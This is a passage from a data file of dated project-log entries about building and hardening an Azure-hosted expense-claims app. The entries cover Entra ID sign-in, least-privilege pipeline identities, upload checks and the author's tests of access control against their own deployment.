    date: '2026-10-09',
    category: 'Secure Expense Claims',
    title: 'Attacking my own access control with real tokens',
    milestone: true,
    workedOn: [
      'Wrote a script that runs 28 access control checks against the deployed app: 24 attacks, and 4 legitimate actions that must work',
      'Ran it in Azure with real Entra ID tokens for each test user',
    ],
    body: [
      "To finish Phase 3 I attacked the app the way a signed-in user would. A script takes real Entra access tokens for Alice, Manny, Fiona and Adam, sets up its own claims, then tries 24 things each user shouldn't be able to do: read someone else's claim or receipt by ID, approve or pay without the role, approve a claim from someone who isn't your report, approve or pay your own claim, smuggle a status field into a new claim, pay the same claim twice, and send forged tokens. Every attack has its expected status written in the script before it runs, and the script fails if any of them gets through. Another 4 checks are legitimate actions, like a manager approving a report's claim, so an API that refused everyone would fail too.",
      "Before trusting a list of passes, I checked the script could fail. I ran it against a copy of the API with the ownership check removed from the claim read endpoint, and it reported the IDOR with a 200 where it expected 404. Then I ran it against Azure. All 24 attacks were refused and the 4 legitimate actions went through. Missing a role got 403, a claim outside your scope got 404, the same answer as an ID that doesn't exist, and the forged tokens got 401. That included a genuine Microsoft-signed token issued for Graph, Alice's token with every role added, and her token resent with alg none.",
      'Getting the tokens into the script was harder than the attacks. Pasting did nothing, because a macOS terminal accepts at most 1024 characters on an input line and an access token is longer, so the script now reads the clipboard instead. Later a separate check looked as if signing out had revoked a token, until I found that copying the command had replaced the token on the clipboard. With that fixed, a token copied before sign-out still worked afterwards, which is how bearer tokens behave. I wrote it up as a known gap.',
      "You can trust a test suite once you've watched it catch the thing it's for, and a security script is no different.",
    ],
    tools: ['Bash', 'curl', 'Microsoft Entra ID', 'Azure Container Apps'],
    tags: [
      'Secure Expense Claims',
      'access control',
      'IDOR',
      'penetration testing',
      'JWT',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC64.webp',
      'SecureExpenseClaims/SEC65.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-28-entra-sign-in-in-azure',
    date: '2026-10-09',
    category: 'Secure Expense Claims',
    title: 'Real sign-in in Azure, and the platform type that mattered',
    workedOn: [
      'Built the web app into the API image so both are served from one origin',
      'Deployed with Entra token validation settings and walked every role in Azure',
    ],
    body: [
      "To get Entra sign-in running in Azure, the API image now builds the React app and serves it from the same Container App, so the browser only talks to one origin and there are no CORS rules to get wrong. The Entra client and tenant IDs are baked into the JavaScript at build time. That made me accept something I'd been treating as private. The images are public on GHCR, so anyone can read those IDs from the bundle. They're identifiers, not credentials, and nothing in the app depends on them being hidden.",
      "The first sign-in in Azure got through the Microsoft login page and then went blank, with AADSTS9002326 in the console. I'd added the Container App's URL to the app registration under the Web platform instead of Single-page application. Entra treats those differently. A Web app is expected to swap the sign-in code for a token on a server using a client secret, while a single-page app does it from the browser with PKCE and no secret. I moved the URL to the right platform and removed the Web entry, so there's no place for anyone to add a client secret to an app that should never have one.",
      "Review caught two config mistakes before they reached Azure. One environment variable name had a single underscore where it needed two, so the API would have read a setting nobody uses, kept no Authority and rejected every token. The image digest also hadn't been bumped, which would have redeployed the old build. Terraform validate passed both, because to Terraform they're just strings. The secret scanner also flagged the API's client ID twice. I marked those single lines as reviewed with an inline allow comment instead of loosening the rule, and squashed the commits so no unmarked copy stayed in the PR's history.",
      'With that fixed, the whole flow worked in Azure with real Entra users. Alice submitted a claim with a receipt, Manny approved it, Fiona paid it, and Adam set the reporting line through the audited admin page. My own unassigned account was refused by Entra before it reached the app.',
      'Configuration fails silently in a way code rarely does, so read the values in a plan or a registration, not just whether they were accepted.',
    ],
    tools: [
      'Microsoft Entra ID',
      'Azure Container Apps',
      'Terraform',
      'Docker',
      'Gitleaks',
    ],
    tags: [
      'Secure Expense Claims',
      'identity',
      'OAuth',
      'configuration',
      'deployment',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC62.webp',
      'SecureExpenseClaims/SEC61.webp',
      'SecureExpenseClaims/SEC63.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-27-assignment-required-wasnt',
    date: '2026-10-09',
    category: 'Secure Expense Claims',
    title: 'The setting that said nobody else could get in',
    workedOn: [
      'Found that an unassigned tenant user could get a token for the API',
      'Required assignment on the web app and made the API reject tokens with no roles',
    ],
    body: [
      "When I set up Entra for the expense claims API, I turned on assignment required on the API's enterprise app and wrote in my notes that unassigned users wouldn't get a token for it. Only four test users had roles. The first time I ran the web app against real Entra, my browser was already signed in to the tenant as me, and the app said Signed in as Charles Goodsir. I had no role assignment at all.",
      "Entra had issued my account an access token for the API, and the API had accepted it. Because the app creates a user's row on their first valid token, I also had a row in the Users table. My token carried no roles, so every real endpoint would have returned 403, but I could still reach the who-am-I endpoint and leave a record behind. The cause is where Entra checks assignment. It's enforced on the app you sign in to, which was the web app, and that still had it switched off. Setting it on the API didn't stop a different client app getting tokens for it.",
      "I fixed it in two places so that one wrong setting can't reopen it. The web app now requires assignment, with only the four test users assigned. The API now refuses any token with no roles before it creates a user, and a test proves that by creating no row. To see both layers work with real tokens, I added myself back to the web app with no role and signed in. Entra let me through, and the API answered the who-am-I call with a 401. When I removed myself again, I got Microsoft's AADSTS50105 refusal page instead. Alice and Manny still submitted and approved a claim.",
      'A security setting is a claim until you try to get past it as someone it should stop, and you can start with your own account.',
    ],
    tools: ['Microsoft Entra ID', 'ASP.NET Core', 'MSAL'],
    tags: ['Secure Expense Claims', 'identity', 'access control', 'finding'],
    screenshots: [
      'SecureExpenseClaims/SEC56.webp',
      'SecureExpenseClaims/SEC57.webp',
      'SecureExpenseClaims/SEC58.webp',
      'SecureExpenseClaims/SEC60.webp',
      'SecureExpenseClaims/SEC59.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-26-breaking-the-token-checks',
    date: '2026-10-09',
    category: 'Secure Expense Claims',
    title: 'Breaking each token check to prove it works',
    workedOn: [
      'Switched the API to validate Entra access tokens outside Development',
      'Added tests for wrong audience, wrong tenant, expiry, wrong key, edited roles, alg none and a missing oid',
    ],
    body: [
      "The API now accepts only Entra access tokens outside Development. The tricky part was the user ID. By default ASP.NET maps the token's sub claim to the user's ID, but in Entra sub is different for every app a person signs in to. The stable value is oid, the user's object ID, so the API maps that instead and refuses any token that doesn't have one.",
      "The tests sign tokens with a local RSA key standing in for Entra's, so they run without a network. There's one valid token and seven bad ones: another app's audience, another tenant's issuer, expired past the five-minute clock skew, signed by a different key, roles edited after signing, alg none with no signature, and no oid.",
      'A passing test proves little on its own, so I switched each check off in turn and watched for its test to go red. Audience, issuer, lifetime and unsigned tokens all failed the right test. The first attempt at bypassing signature checks only broke the valid-token test, because it failed a different check, so it proved nothing. A second attempt that turned signature validation off made all three signature tests go red.',
      'When I pasted in the new auth block, I replaced too much and deleted authorization, error handling and the rate limiter. The diff review caught it before commit, with all 61 tests failing.',
      'A security test has only proven something once you have seen it fail with the control switched off.',
    ],
    tools: ['ASP.NET Core', 'xUnit', 'Microsoft Entra ID'],
    tags: ['Secure Expense Claims', 'authentication', 'JWT', 'testing'],
    screenshots: ['SecureExpenseClaims/SEC55.webp'],
  },
  {
    id: 'secure-expense-claims-entry-25-roles-live-in-entra',
    date: '2026-10-09',
    category: 'Secure Expense Claims',
    title: 'Putting the roles where the admin cannot reach them',
    workedOn: [
      'Registered the API and SPA in Entra ID with four app roles and a single scope',
      'Created four test users and assigned their roles on the API enterprise app',
    ],
    body: [
      'Phase 3 swaps the stub sign-in for Entra ID. I registered the API with four app roles (Employee, Manager, Finance, Admin) and one scope the web app asks for, plus a single-page app registration with no secret. The roles and scope live in a JSON file in the repo with fixed IDs, because role assignments point at the ID while tokens carry the name. If a rebuild generated new IDs, every assignment would stop matching.',
      "I did this by hand rather than in Terraform. Managing app registrations from the pipeline would mean giving the deploy identity a tenant-wide Graph permission, and the rule so far has been that the pipeline only touches its own resource group. I also switched on assignment required on the API, so a user in the tenant with no role assigned shouldn't get a token for it at all. I'll test that in the attack step instead of trusting the setting.",
      "Entra holds the role assignments, so an Admin can't grant themselves Finance from inside the app. I got to see that from the other side when I gave Adam the Employee role by mistake. The only way to fix it was in Entra, by removing the assignment and adding Admin. Nothing inside the app could have changed it.",
      "If the people who use an app can change their own permissions in it, keep the grants somewhere the app can't write.",
    ],
    tools: ['Microsoft Entra ID', 'Azure CLI', 'Microsoft Graph'],
    tags: [
      'Secure Expense Claims',
      'identity',
      'access control',
      'least privilege',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC53.webp',
      'SecureExpenseClaims/SEC54.webp',
      'SecureExpenseClaims/SEC52.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-24-weekly-drift-check',
    date: '2026-10-08',
    category: 'Secure Expense Claims',
    title: 'A drift check for an environment that is usually not there',
    milestone: true,
    workedOn: [
      'Added a weekly drift check that runs terraform plan -detailed-exitcode with the read-only pipeline identity',
      'Proved it by tagging a storage account in the portal, then removing the tag',
    ],
    body: [
      "The last step of Phase 2 is a scheduled GitHub Actions workflow that compares Azure with the Terraform code every Monday morning. It plans with the read-only identity and has no apply job and no approval gate, so it can report drift but never fix it. Terraform's -detailed-exitcode returns 0 when everything matches, 1 on an error and 2 on drift, and anything other than 0 turns the run red.",
      "I destroy this environment at the end of every session to keep the cost near zero. A naive check would wake up on Monday, find nothing deployed and go red, wanting to create everything. A check that's always red gets ignored. So the workflow first looks at Terraform state, and if it's empty, it reports the environment as torn down and passes. If someone deleted resources by hand, state would still list them and the plan would catch it.",
      "To test it, I added a drifttest tag to the receipts storage account in the portal. Nothing happened at first, because changing something in Azure doesn't trigger a GitHub workflow. That's why the check runs on a schedule. When I ran the check by hand, it went red with exit code 2 and a plan to remove the tag. After I deleted the tag, the next run was green. Earlier in the phase, an ordinary PR plan caught real drift that I hadn't caused, when Azure added a service endpoint to the Postgres subnet.",
      'Drift happens outside your repository, so nothing in your repository will notice it unless you go and ask on a schedule.',
    ],
    tools: ['GitHub Actions', 'Terraform', 'Azure'],
    tags: [
      'Secure Expense Claims',
      'CI/CD pipeline',
      'drift',
      'infrastructure as code',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC49.webp',
      'SecureExpenseClaims/SEC50.webp',
      'SecureExpenseClaims/SEC51.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-23-database-role-and-access-review',
    date: '2026-10-08',
    category: 'Secure Expense Claims',
    title: 'Audit rows the app itself cannot delete',
    workedOn: [
      'Added a migration job that creates the API database role with DML-only grants and insert-only audit rows',
      'Found and removed a leftover pipeline identity with Contributor on the whole subscription',
    ],
    body: [
      "The API now reaches Postgres with its own managed identity, and that identity only has the rights a migration job grants it. The job runs the same image with a --migrate flag, signed in as a separate identity that is the server's Entra admin. It applies migrations, creates the API's role mapped to its object ID, and grants read and write on the app's tables. The audit table only gets SELECT and INSERT. Until now, the rule that audit records can't be edited held only because the API had no endpoint for it. Now the database refuses as well, which a test proves by trying UPDATE, DELETE and ALTER TABLE as that role.",
      "The first job run failed with 42883: function does not exist. Azure installs its Entra role functions only in the postgres database, and the job was connected to the app's database. Switching databases on the open connection looked like the easy fix, but a quick local test showed Npgsql drops the token provider when it reconnects. So the job opens a second connection to postgres, signed in the same way. I wrote a test that puts a stand-in function in a separate database. With the old code, it fails with the same 42883.",
      "The leftover service principal from my finished landing zone project, the one in the last entry's screenshot, had more access than that list showed. It still had Contributor on the whole subscription, plus Blob Data Contributor on the entire Terraform state account, which includes this project's state. Everything in this project is scoped to one resource group and one container, and an old identity nobody was watching could have bypassed all of it. I disabled its pipelines and removed both roles.",
      'Check least privilege across everything that can reach a resource, including identities left over from finished work.',
    ],
    tools: [
      'Azure Container Apps',
      'PostgreSQL',
      'Entra ID',
      'Azure RBAC',
      'Npgsql',
      'xUnit',
    ],
    tags: [
      'Secure Expense Claims',
      'least privilege',
      'audit integrity',
      'access review',
      'managed identity',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC48.webp',
      'SecureExpenseClaims/SEC47.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-22-digest-deploy-dev-auth-off',
    date: '2026-10-08',
    category: 'Secure Expense Claims',
    title: 'The dev login headers do nothing in Azure',
    workedOn: [
      'Pushed scanned images to GHCR from main only, and deployed the API to Container Apps pinned by digest',
      'Let the pipeline assign one specific role through a conditional RBAC delegation, and proved dev sign-in is off in Production',
    ],
    body: [
      "The API is running in Azure Container Apps now. CI pushes images to GHCR from the same job that scans them with Trivy, so the registry only gets images that passed the scan, and the push step only runs on main. On the PR run it showed as skipped. Terraform pins the image by its sha256 digest rather than a tag, because a tag can be moved to point at different content and a digest can't.",
      "The app's identity needed blob access on the receipts container, but the pipeline's deploy identity is a Contributor, and Contributors can't assign roles. Making it Owner would let it grant anything, including to itself. Instead I gave it Role Based Access Control Administrator with a condition that it can only assign or remove Storage Blob Data Contributor, and Terraform scopes that assignment to the one container.",
      "Taking a screenshot of the resource group's role assignments turned up something I hadn't meant to leave there. The old landing zone pipeline's service principal still had Contributor on it. That project is finished, but anything that could still sign in as it could change these resources without going through the approval gate. The screenshot shows it because I took it first. I removed it straight after, and the next entry covers how far its access went.",
      "Locally the API accepts X-Dev-User and X-Dev-Roles headers so I can test each role without Entra. That stub must never run in Azure. With ASPNETCORE_ENVIRONMENT left unset, the container logs Hosting environment: Production, and a request with Admin dev headers got 401, the same as no headers at all. The readiness check returns 503, because the app's identity doesn't have a database role yet.",
      "Review caught two things that the build didn't. A YAML indentation slip nested the image job inside another job, which actionlint rejected. And while pasting the managed identity change, I deleted the block that registers authentication, health checks and problem details. It still compiled. I only found it by diffing against the version I'd tested.",
      "A green build only tells you the code that's there compiles. To catch a security control that has disappeared, you have to compare against what you meant to ship.",
    ],
    tools: [
      'GitHub Actions',
      'GHCR',
      'Trivy',
      'Terraform',
      'Azure Container Apps',
      'Azure RBAC',
    ],
    tags: [
      'Secure Expense Claims',
      'CI/CD pipeline',
      'least privilege',
      'supply chain',
      'authentication',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC44.webp',
      'SecureExpenseClaims/SEC43.webp',
      'SecureExpenseClaims/SEC45.webp',
      'SecureExpenseClaims/SEC46.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-21-drift-and-cancelled-apply',
    date: '2026-10-08',
    category: 'Secure Expense Claims',
    title: 'The plan was right, and I approved it anyway',
    workedOn: [
      'Added Postgres Flexible Server injected into the VNet with Entra-only auth, and receipts storage with keys disabled and a subnet firewall',
      'Traced unexpected drift on the Postgres subnet to Azure, and recovered from a cancelled apply',
    ],
    body: [
      'Postgres and receipt storage went into Azure today. The database sits in its own delegated subnet with no public address, and password login is switched off, so the only admin is a managed identity that will run migrations later. Storage has account keys disabled and a firewall that only admits traffic from the apps subnet. From my laptop, a request to the container came back 403 AuthorizationFailure, which is the firewall rejecting me before any auth is checked.',
      "The storage PR plan showed 2 to change when I expected 1. The extra change was Terraform trying to remove a Microsoft.Storage service endpoint from the Postgres subnet, and I hadn't added it. The Azure activity log showed the Postgres service itself had written to the subnet a minute after creating the server. I declared the endpoint in code so plans stop fighting it.",
      "Before that fix was in, though, I merged the first commit and approved its apply with the 2-to-change plan still in it. It removed the endpoint, and I cancelled it partway through creating the storage account. That left the account in Azure but not in Terraform state, and left the state lock held by a run that no longer existed, so the fix's apply failed on the lock. I broke the lease on the state blob, deleted the orphaned account and re-ran the apply.",
      'An approval gate only checks what the approver reads, and once an apply has started, letting it finish and fixing forward usually does less damage than killing it.',
    ],
    tools: [
      'Terraform',
      'Azure',
      'PostgreSQL',
      'Azure Storage',
      'GitHub Actions',
    ],
    tags: [
      'Secure Expense Claims',
      'CI/CD pipeline',
      'drift',
      'network isolation',
      'incident',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC42.webp',
      'SecureExpenseClaims/SEC40.webp',
      'SecureExpenseClaims/SEC41.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-20-pipeline-identity-azure',
    date: '2026-10-08',
    category: 'Secure Expense Claims',
    title: 'A pipeline that can only do what it was given',
    workedOn: [
      'Set up OIDC sign-in from GitHub Actions to Azure with separate plan and deploy identities',
      'Added Terraform plan on pull requests and an approval-gated apply on main',
    ],
    body: [
      "Phase 2 puts the app in Azure, so the pipeline needed a way in without stored secrets. GitHub Actions signs in with OIDC as one of two managed identities. The plan identity can read the resource group and read Terraform state, and only pull requests and main can use it. The deploy identity can change things, but Azure only issues it a token for a job running in a GitHub environment that waits for my approval. Both identities live in a separate resource group the pipeline has no rights over, so it can't change its own access.",
      "The first plan failed with AADSTS700213. My repo uses GitHub's immutable OIDC subjects, which include the numeric owner and repo IDs, and I had federated the name-only format. I kept the stricter format: if I delete or rename the repo, someone else can claim its name, but GitHub never reuses the ID. The second failure came from the read-only identity working as designed. With no state yet, terraform init tries to write an empty one, and the plan identity has no write access. I seeded the state once with a temporary role on my own account, removed it afterwards, and PR plans now run without taking a lock.",
      "Then I tested the boundary. The deploy identity's client ID is a plain variable in a public repo, so I pointed the PR plan job at it on purpose. Azure refused with AADSTS700213 because a pull request isn't the approved environment, and the PR couldn't merge. I also caught myself out: a PR merged with its Terraform plan still red, because I'd turned on auto-merge and the new checks weren't required yet. Both are required now.",
      'Assume anyone can read your identifiers. Your access depends on what the other side checks before it issues a token, so test that by asking for more than you should get.',
    ],
    tools: [
      'GitHub Actions',
      'Terraform',
      'Azure',
      'OIDC',
      'Managed identities',
    ],
    tags: [
      'Secure Expense Claims',
      'CI/CD pipeline',
      'identity',
      'least privilege',
      'Phase 2',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC38.webp',
      'SecureExpenseClaims/SEC35.webp',
      'SecureExpenseClaims/SEC36.webp',
      'SecureExpenseClaims/SEC37.webp',
      'SecureExpenseClaims/SEC39.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-19-compose-phase-1',
    date: '2026-10-07',
    category: 'Secure Expense Claims',
    milestone: true,
    title: 'The whole app in containers, and a limit that came first',
    workedOn: [
      'Ran the API and frontend in Docker Compose behind nginx',
      'Walked every role through the workflow and tested the controls on the container path',
    ],
    body: [
      "Phase 1 is finished. The API and frontend now run in Docker Compose next to Postgres and the blob emulator, with nginx serving the frontend and forwarding /api to the API. Only nginx publishes a port, and only on 127.0.0.1. The API has no published port at all, so from my Mac it doesn't answer, and the only way in is through nginx. In Azure, the Container Apps ingress will play the same role.",
      "The non-obvious part was a limit I didn't set. nginx rejects request bodies over 1 MB by default, before they reach the API. The API's 5 MB receipt limit would never have applied, and a 2 MB receipt came back as nginx's own HTML 413 page, which the frontend can't read. I raised nginx's limit just above 5 MB so the API stays the control that decides, and checked that the 2 MB upload failed without that line and worked with it.",
      "Then I tested the controls on the container path. Alice submitted a claim with a receipt, Manny downloaded it under a name the server chose and approved it, Fiona paid it, and Adam's audit log showed all three steps with names. An HTML file renamed to .pdf was still rejected with 415. Most importantly, the dev sign-in that trusts two headers only exists because Compose sets the environment to Development. I ran the same API image as Production and sent Adam's admin headers, and it returned 401. The same headers through Compose returned 200.",
      'Every layer in front of a control can quietly replace it. A proxy, a gateway or a load balancer with its own default limit decides first, so test controls through the path real traffic takes.',
    ],
    tools: ['Docker Compose', 'nginx', 'ASP.NET Core', 'curl'],
    tags: [
      'Secure Expense Claims',
      'containers',
      'access control',
      'file upload',
      'Phase 1',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC34.webp',
      'SecureExpenseClaims/SEC33.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-18-receipt-uploads-frontend',
    date: '2026-10-07',
    category: 'Secure Expense Claims',
    title: 'Receipts in the browser, and a header I nearly broke',
    workedOn: [
      'Added receipt upload and download to the claim tables',
      'Added a render test that checks which sections each user sees',
    ],
    body: [
      "Receipts can now be uploaded and downloaded from the claim tables. Uploads only show on drafts, matching the API, and managers and finance get download links in their queues. The non-obvious part was the request function. It added a JSON content type to every request, which would have replaced the multipart header the browser builds for a file upload, boundary and all, and the API couldn't have read the file. It now only sets JSON when the body is a string, and a test fails if that changes.",
      "Downloads can't be plain links, because a link can't send the sign-in headers. The page fetches the file, wraps it in a temporary blob URL and saves it under the name the API chose, receipt-<id>.pdf, never the uploader's name. In the browser I uploaded a real PDF, then an HTML file renamed to .pdf, which showed 415 Unsupported Media Type on the row. Through the dev proxy, a 6 MB file came back 413. The accept attribute on the file picker only filters the dialog. The magic byte check in the API is what stops a disguised file.",
      "I also added the render test I'd wanted since the payments page. It renders the app as each seeded user and checks which sections appear, and with the My claims line removed it failed for Alice, Manny and Fiona. Review still mattered: my edit dropped the line that passes a caller's own headers through the request function. Nothing passes headers yet, so every test passed, but the first Entra ID token in Phase 3 would have vanished without an error.",
      'When a test suite passes, ask what it never exercises. A line nothing calls yet can be deleted without a single failure.',
    ],
    tools: ['React', 'TypeScript', 'Vitest', 'Testing Library', 'jsdom'],
    tags: ['Secure Expense Claims', 'frontend', 'file upload', 'testing'],
    screenshots: ['SecureExpenseClaims/SEC32.webp'],
  },
  {
    id: 'secure-expense-claims-entry-17-payments-page',
    date: '2026-10-07',
    category: 'Secure Expense Claims',
    title: 'Three pages, and a green build with one missing',
    workedOn: [
      'Built the frontend with a development sign-in picker and pages for claims, approvals and payments',
      'Added Vitest to CI and showed the API refuses a payment the UI never offers',
    ],
    body: [
      "The frontend now has a page for each role. A development-only picker signs me in as one of the four seeded users. Employees get My claims, managers get approvals and finance gets payments. The approvals and payments pages were nearly identical, so they share one queue component. None of the pages has rules of its own: the Vite dev server forwards /api to the .NET API, one function adds the sign-in headers, and the API decides what each person sees. I tested the whole path in the browser: Alice submitted a claim, Manny approved it, Fiona paid it, and Alice's list showed it as Paid.",
      "Two problems got past me before review. The first version silenced two React lint warnings with a comment. They were pointing at a real race: if I switched user while the list was loading, the previous user's response could replace the new one. The page now ignores responses for a user who is no longer selected. Later, my edit to the main app file deleted the My claims page entirely. Lint, the TypeScript build and the Vitest tests all passed, because the page still compiled even though nothing used it. I only caught it by comparing the file with the version I'd tested in the browser.",
      "Hiding a button isn't a control, so I tried paying one of Alice's approved claims as Alice, with curl and her development headers. The API returned 403, because the finance role check runs before any code. It's a 403 rather than a 404 because this is a role check, not a question of whether the claim exists. I also split the no-manager submit error from the not-a-draft one. Both were a bare 409, but only one needs an admin to fix it, so it now says so.",
      "A green build only proves what the checks look at. If nothing renders the page, nothing notices when it's gone.",
    ],
    tools: ['React', 'TypeScript', 'Vite', 'Vitest', 'ASP.NET Core', 'curl'],
    tags: [
      'Secure Expense Claims',
      'frontend',
      'access control',
      'testing',
      'CI/CD pipeline',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC28.webp',
      'SecureExpenseClaims/SEC30.webp',
      'SecureExpenseClaims/SEC31.webp',
      'SecureExpenseClaims/SEC26.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-14-admin-and-seed',
    date: '2026-10-07',
    category: 'Secure Expense Claims',
    title: 'An admin who can move people but not money',
    workedOn: [
      'Added admin endpoints to list users, change reporting lines and read the audit log',
      'Added four Development-only seed users, one per role',
    ],
    body: [
      "Checking the plan against what I'd built, I found the Admin role had no API at all, and Phase 1 isn't done until every role works. An admin can list users, change someone's manager and read the audit log. The user list leaves out bank details, because admins manage people, not payments. The Admin role has no approve or pay permissions, and a test proves an admin calling approve gets a 403.",
      "Changing a manager decides who can approve someone's money, so it writes its own audit row with who made the change and the old and new manager. A test changes an employee's manager, then checks the old manager now gets a 404 on that employee's claim while the new manager can approve it. When I stopped auditing the change, the test failed, and the same happened when I allowed someone to be their own manager.",
      'In Development, the app now applies its migrations and adds four test users at startup: Alice, Manny, Fiona and Adam. The seed is code that only runs locally, not migration data, which would also have run in production. That broke the error-handling test, which points the database at a dead port on purpose, so the startup work can be switched off for that one test. My own mistake was writing "Set Manager" with a space while every other audit action is one word. The test caught it, and later detections will search for those names exactly.',
      'Every way of changing who can approve money needs the same audit trail as approving it.',
    ],
    tools: ['ASP.NET Core', 'EF Core', 'xUnit'],
    tags: [
      'Secure Expense Claims',
      'access control',
      'separation of duties',
      'audit logging',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC23.webp',
      'SecureExpenseClaims/SEC24.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-13-errors-and-rate-limits',
    date: '2026-10-07',
    category: 'Secure Expense Claims',
    title: 'Errors that say nothing useful to an attacker',
    workedOn: [
      'Replaced stack traces in error responses with a generic problem and a trace ID',
      'Added a per-user rate limit of 100 requests a minute',
    ],
    body: [
      "Before changing anything, I forced a real failure by pointing the API at a database port where nothing was listening. The response was plain text containing the Npgsql exception and its stack trace, which is .NET's developer exception page and on by default in Development. Now every error comes back as a problem-details response with a status, a generic title and a trace ID, in every environment, so what I test against is what production sends. The stack trace still goes to the server log, and the trace ID links the two.",
      "The first version turned a 400 into a 500. In Development, ASP.NET reports a malformed request body by throwing an exception, and my handler caught that like any other error. The mass-assignment test from earlier failed, which is how I found it. The handler now keeps the original status for bad requests, so a client's mistake isn't reported as a server error.",
      'Rate limiting gives each signed-in user their own budget of 100 requests a minute, and anonymous callers are counted by IP address. Health checks are exempt, because the platform calls them constantly. The test lowers the limit to 3: the fourth request gets a 429 while a second user still gets through. With the limiter removed the test failed, and with one shared budget for everyone the second user was blocked too, so the test caught both.',
      "An error handler needs the same testing as any other control, because a handler that catches everything also catches errors that were never the server's fault.",
    ],
    tools: ['ASP.NET Core', 'xUnit', 'Testcontainers'],
    tags: [
      'Secure Expense Claims',
      'error handling',
      'rate limiting',
      'testing',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC22.webp',
      'SecureExpenseClaims/SEC21.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-12-receipt-uploads',
    date: '2026-10-07',
    category: 'Secure Expense Claims',
    title: 'Receipt uploads checked by content, not by name',
    workedOn: [
      'Added receipt uploads to Blob Storage, with Azurite running locally and in tests',
      'Checked file types by their first bytes, capped uploads at 5 MB and served downloads only to people who can see the claim',
    ],
    body: [
      "Receipts are the first part of the app where users send files, so they get their own checks. The API reads the first bytes of each upload and only accepts PDF, PNG or JPEG signatures. The uploader chooses both the file name and the Content-Type header, so the API ignores them. When I sent a text file named fake.pdf as application/pdf, it came back as a 415. The server stores each file under a name it generates from the receipt's ID, and downloads come back as attachments with a name the server chooses, so an uploaded file is never shown inside the app.",
      'Who can download a receipt follows the same rules as the claim: the owner, their manager, and finance once the claim is approved. Everyone else gets a 404. I reused the manager and finance queries from the approval workflow rather than writing the rules again. I capped uploads at 5 MB in two places. The real web server stops reading the request past the limit, which I checked with a 6 MB upload that came back as a 413. The test server ignores that limit, so the code checks the file size as well.',
      'My own mistake was a connection string I nested inside the Logging section. All 42 tests passed with it, because the test setup provides its own connection string, and the app only crashed when I ran it myself.',
      "Passing tests only say something about the configuration they use, and local settings files weren't part of it.",
    ],
    tools: [
      'ASP.NET Core',
      'Azure Blob Storage',
      'Azurite',
      'Testcontainers',
      'xUnit',
    ],
    tags: [
      'Secure Expense Claims',
      'file upload security',
      'access control',
      'testing',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC19.webp',
      'SecureExpenseClaims/SEC20.webp',
      'SecureExpenseClaims/SEC18.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-11-approval-workflow',
    date: '2026-10-06',
    category: 'Secure Expense Claims',
    title: 'Approvals that can only come from the right manager',
    workedOn: [
      'Added submit, approve, reject and pay, with an audit row for every change',
      'Tested the manager, self-approval and finance rules, allowed and denied',
    ],
    body: [
      "Claims can now move through the whole workflow: an employee submits, their manager approves or rejects, and finance pays. Each rule sits in the query that loads the claim. A manager only finds claims from their own direct reports, which is a join to the Users table, and never their own. Finance only finds approved or paid claims, and never their own. If you can't act on a claim, the query doesn't load it and you get a 404.",
      'Separation of duties needed its own check. "Is this my direct report?" and "is this my own claim?" are different questions, and the second only matters when someone is recorded as their own manager. I wrote a test with that data, then removed the "not my own claim" condition to check the test would catch it. It failed. Removing the manager relationship failed the cross-team and approvals-list tests the same way.',
      "Every status change writes an audit row with who did it, taken from the signed-in identity, and the old and new status. The row and the status change go in the same SaveChanges call, which EF runs as one database transaction, so an approval can't exist without its record. A test that runs submit, approve and pay checks the audit trail reads Submit, Approve, Pay.",
      'Separation of duties needs a test with data that should never exist, because that data is the case the rule is for.',
    ],
    tools: ['ASP.NET Core', 'EF Core', 'xUnit', 'Testcontainers'],
    tags: [
      'Secure Expense Claims',
      'access control',
      'separation of duties',
      'audit logging',
      'testing',
    ],
    screenshots: ['SecureExpenseClaims/SEC17.webp'],
  },
  {
    id: 'secure-expense-claims-entry-10-employee-claims',
    date: '2026-10-06',
    category: 'Secure Expense Claims',
    title: 'Claims only their owner can see',
    workedOn: [
      'Added endpoints for employees to create, list, read and edit their own claims',
      'Tested every ownership and validation rule, allowed and denied',
    ],
    body: [
      "The first real features are for employees: they can create a claim, list their own claims, read one, and edit it while it's still a draft. The ownership check sits inside the database query, which only returns a claim if its ID and owner both match. Someone else's claim returns 404, the same as a claim that doesn't exist, so changing the ID in the URL reveals nothing.",
      'Requests use their own small types with only the fields a caller may set, never the database entity, so a caller can\'t set status or owner by adding them to the JSON. The API rejects unknown fields with a 400 instead of ignoring them, so a request with "status":"Approved" fails visibly. .NET 10\'s built-in validation checks the amount range before my code runs, and the database constraint from earlier is still behind it.',
      "There are 12 new tests, one for each allowed and denied case: reading and editing another person's claim, listing, mass assignment, editing a submitted claim, out-of-range amounts, the wrong role, an unknown user and no sign-in. I checked they could fail by removing the owner check from the query, which failed the two cross-user tests, and by allowing unknown JSON fields, which failed the mass-assignment test.",
      'If the authorization rule lives in the query that fetches the data, nobody can skip it by forgetting a separate check afterwards.',
    ],
    tools: ['ASP.NET Core', 'EF Core', 'xUnit', 'Testcontainers'],
    tags: [
      'Secure Expense Claims',
      'access control',
      'IDOR',
      'mass assignment',
      'testing',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC15.webp',
